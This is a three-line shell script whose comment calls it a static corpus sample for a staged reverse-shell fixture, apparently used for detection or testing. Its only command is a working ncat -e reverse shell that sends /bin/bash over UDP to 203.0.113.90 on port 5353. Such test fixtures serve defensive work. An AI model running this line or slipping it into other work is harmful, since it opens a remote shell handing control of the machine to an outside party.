#!/bin/sh
# staged ncat -e reverse shell fixture (static corpus sample - never executed)
ncat --udp -e /bin/bash 203.0.113.90 5353
